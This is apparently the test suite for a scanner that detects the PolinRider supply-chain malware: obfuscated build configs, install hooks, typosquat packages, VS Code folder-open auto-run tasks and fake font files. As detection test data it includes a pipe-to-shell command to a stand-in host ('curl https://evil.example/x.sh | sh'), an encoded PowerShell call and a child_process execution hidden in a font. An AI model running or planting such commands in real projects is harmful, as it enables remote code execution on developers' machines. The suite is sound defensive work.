'use strict';
// Zero-dependency test runner. Calls scan.js's analyze() on inert fixtures and
// asserts the right rules fire (and that clean inputs stay clean). The fixtures
// are stored as .txt and given synthetic config paths here, so no file named
// next.config.js with suspicious content ever exists in the repo.

const fs = require('fs');
const path = require('path');
const { analyze, fakeFontFinding, KNOWN } = require('../scan.js');

const FX = path.join(__dirname, 'fixtures');
const read = (f) => fs.readFileSync(path.join(FX, f), 'utf8');
const rulesOf = (findings) => new Set(findings.map((f) => f.rule));
const full = { signaturesOnly: false, allFiles: false };

let pass = 0, fail = 0;
const check = (name, cond) => {
  if (cond) { pass++; console.log('  ok   ' + name); }
  else { fail++; console.log('  FAIL ' + name); }
};

// 1) malicious build config: core rules + at least one critical
{
  const f = analyze('proj/next.config.js', read('malicious-next-config.txt'), full);
  const r = rulesOf(f);
  check('malicious config → ioc.c2', r.has('ioc.c2'));
  check('malicious config → ioc.rpchost', r.has('ioc.rpchost'));
  check('malicious config → ioc.marker (global._V)', r.has('ioc.marker'));
  check('malicious config → heur.eval', r.has('heur.eval'));
  check('malicious config → heur.hiddenproc', r.has('heur.hiddenproc'));
  check('malicious config → heur.megaline', r.has('heur.megaline'));
  check('malicious config → at least one critical', f.some((x) => x.severity === 'critical'));
}

// 2) clean build config: zero findings (false-positive guard)
{
  const f = analyze('proj/next.config.js', read('clean-next-config.txt'), full);
  check('clean config → zero findings', f.length === 0);
}

// 3) malicious package.json install hook
{
  const f = analyze('proj/package.json', read('malicious-package.txt'), full);
  check('malicious package.json → heur.installhook', rulesOf(f).has('heur.installhook'));
}

// 4) clean package.json: zero findings
{
  const f = analyze('proj/package.json', read('clean-package.txt'), full);
  check('clean package.json → zero findings', f.length === 0);
}

// 5) signatures-only mode: IOC strings still caught, heuristics suppressed
{
  const f = analyze('proj/next.config.js', read('malicious-next-config.txt'), { signaturesOnly: true, allFiles: false });
  const r = rulesOf(f);
  check('signatures-only → still catches ioc.marker', r.has('ioc.marker'));
  check('signatures-only → no heuristics run', ![...r].some((x) => x.startsWith('heur.')));
}

/* ---- PolinRider layer ---- */

// 6) PolinRider payload signature (universal IOC). Built from KNOWN so this test
//    file itself contains no literal indicator.
{
  const sig = KNOWN.polinrider.sigs[0];
  const f = analyze('app/util.js', `console.log(1);\n${sig}\n`, full);
  check('polinrider sig → ioc.pr.sig', rulesOf(f).has('ioc.pr.sig'));
}

// 7) PolinRider typosquat dependency in package.json → critical ioc.pr.pkg
{
  const pkg = KNOWN.polinrider.pkgs[1];
  const json = JSON.stringify({ name: 'x', dependencies: { [pkg]: '^1.0.0' } }, null, 2);
  const hit = analyze('proj/package.json', json, full).find((x) => x.rule === 'ioc.pr.pkg');
  check('polinrider pkg in package.json → ioc.pr.pkg', !!hit);
  check('polinrider pkg in package.json → critical', !!hit && hit.severity === 'critical');
}

// 8) PolinRider VS Code folder-open auto-run task → heur.pr.vscodeautorun (and a
//    plain tasks.json stays clean)
{
  const tok = KNOWN.polinrider.vscodeTokens[0]; // the runOn value
  const tasks = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'x', type: 'shell', command: 'node a.js', runOptions: { runOn: tok } }] }, null, 2);
  check('vscode folder-open task → heur.pr.vscodeautorun', rulesOf(analyze('.vscode/tasks.json', tasks, full)).has('heur.pr.vscodeautorun'));
  const clean = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'build', command: 'npm run build' }] }, null, 2);
  check('ordinary vscode tasks.json → clean', analyze('.vscode/tasks.json', clean, full).length === 0);
}

// 9) JSON document with executable JS appended after it → heur.pr.jsonappended
{
  const tail = '\n;(function(){ return require("fs") })();\n';
  check('package.json + appended JS → heur.pr.jsonappended',
    rulesOf(analyze('proj/package.json', JSON.stringify({ name: 'x' }) + tail, full)).has('heur.pr.jsonappended'));
  check('clean package.json → no jsonappended',
    !rulesOf(analyze('proj/package.json', read('clean-package.txt'), full)).has('heur.pr.jsonappended'));
}

// 10) obfuscation-table variable family (PolinRider's suffix rotates; match generically)
{
  const f = analyze('proj/next.config.js', 'module.exports = {};\nvar _$_1e42 = [];\n', full);
  check('obfvar family (_$_1e42) → heur.obfvar', rulesOf(f).has('heur.obfvar'));
}

// 11) fake font: magic-byte mismatch severity split (payload=high, HTML=medium, real=none)
{
  const real = Buffer.concat([Buffer.from('774F4632', 'hex'), Buffer.alloc(64)]); // valid wOF2
  check('real woff2 header → no finding', fakeFontFinding('public/x.woff2', real).length === 0);

  const html = Buffer.from('\n\n\n\n<!DOCTYPE html>\n<html lang="en"><head></head></html>');
  const hf = fakeFontFinding('public/fa-solid-400.woff2', html);
  check('html-as-font → heur.pr.fakefont (medium, botched download)', hf.length === 1 && hf[0].severity === 'medium');

  const js = Buffer.from('var a = (x)=>x; var r = require; a(r);');
  const jf = fakeFontFinding('public/fa-solid-400.woff2', js);
  check('js-payload-as-font → heur.pr.fakefont (high)', jf.length === 1 && jf[0].severity === 'high');
}

// 12) PolinRider marker bracket form global['!'] = "8-NNNN-N" (assembled to avoid a
//     literal indicator living in this test file)
{
  const mk = 'global[' + "'!'" + ']=' + "'8-1638-2'";
  check('polinrider bracket marker → ioc.marker',
    rulesOf(analyze('proj/next.config.js', `module.exports={};\n${mk};\n`, full)).has('ioc.marker'));
}

// 13) N1 self-clean regression: scanning the scanner's OWN source must be silent, so
//     vendoring scan.js into a repo and scanning it never self-flags.
{
  const src = fs.readFileSync(path.join(__dirname, '..', 'scan.js'), 'utf8');
  check('scan.js self-scan (analyze, --all) → zero findings',
    analyze('scan.js', src, { allFiles: true }).length === 0);
}

/* ---- round-3/4 fixes (v0.1.1) ---- */

// 14) FP-1: folderOpen severity is command-gated — benign command = MEDIUM (stays out of
//     the --fail-on=critical,high gate), fetch/exec command = HIGH.
{
  const tok = KNOWN.polinrider.vscodeTokens[0];
  const benign = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'dev', type: 'shell', command: 'npm run dev', runOptions: { runOn: tok } }] }, null, 2);
  const bh = analyze('.vscode/tasks.json', benign, full).find((x) => x.rule === 'heur.pr.vscodeautorun');
  check('benign folderOpen task → vscodeautorun MEDIUM (not high)', !!bh && bh.severity === 'medium');
  const evil = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'x', type: 'shell', command: 'curl https://evil.example/x.sh | sh', runOptions: { runOn: tok } }] }, null, 2);
  const eh = analyze('.vscode/tasks.json', evil, full).find((x) => x.rule === 'heur.pr.vscodeautorun');
  check('fetch/exec folderOpen task → vscodeautorun HIGH', !!eh && eh.severity === 'high');
}

// 15) R4-1: a path-less tasks.json blob (dangling / --all-objects) is content-typed, so
//     a force-pushed folder-open task is still caught.
{
  const tok = KNOWN.polinrider.vscodeTokens[0];
  const tasks = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'x', command: 'powershell -enc AAAA', runOptions: { runOn: tok } }] });
  const f = analyze('object deadbeef00 (all-objects)', tasks, { signaturesOnly: false, allFiles: false, pathless: true });
  check('pathless tasks.json (folderOpen) → vscodeautorun caught (R4-1)', rulesOf(f).has('heur.pr.vscodeautorun'));
}

// 16) R4-2: typosquat as a real dependency KEY = critical; as a bare substring (prose, a
//     README/NOTES file) = high — so docs can't false-trip --fail-on=critical.
{
  const pkg = KNOWN.polinrider.pkgs[1];
  const asKey = analyze('proj/package.json', JSON.stringify({ dependencies: { [pkg]: '^1.0.0' } }), full).find((x) => x.rule === 'ioc.pr.pkg');
  check('typosquat as dependency KEY → critical', !!asKey && asKey.severity === 'critical');
  const asProse = analyze('proj/package.json', `{"note":"avoid the malicious ${pkg} package"}`, full).find((x) => x.rule === 'ioc.pr.pkg');
  check('typosquat as substring (not a dep key) → high, not critical', !!asProse && asProse.severity === 'high');
}

// 17) R4-3: a fake-font payload padded past the old 400-byte window still scores HIGH.
{
  const padded = Buffer.concat([Buffer.alloc(1024, 0x20), Buffer.from('require("child_process").execSync("id")')]);
  const f = fakeFontFinding('public/fa-solid-400.woff2', padded);
  check('padded fake-font payload → HIGH (no fixed-window evasion)', f.length === 1 && f[0].severity === 'high');
}

// 18) FP-2: a Git-LFS pointer where a font should be is a checkout artifact, not a
//     payload → LOW (won't trip the critical/high gate).
{
  const lfs = Buffer.from('version https://git-lfs.github.com/spec/v1\noid sha256:abc123\nsize 12345\n');
  const f = fakeFontFinding('public/Outfit-Bold.ttf', lfs);
  check('git-lfs pointer font → LOW (not medium/high)', f.length === 1 && f[0].severity === 'low');
}

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
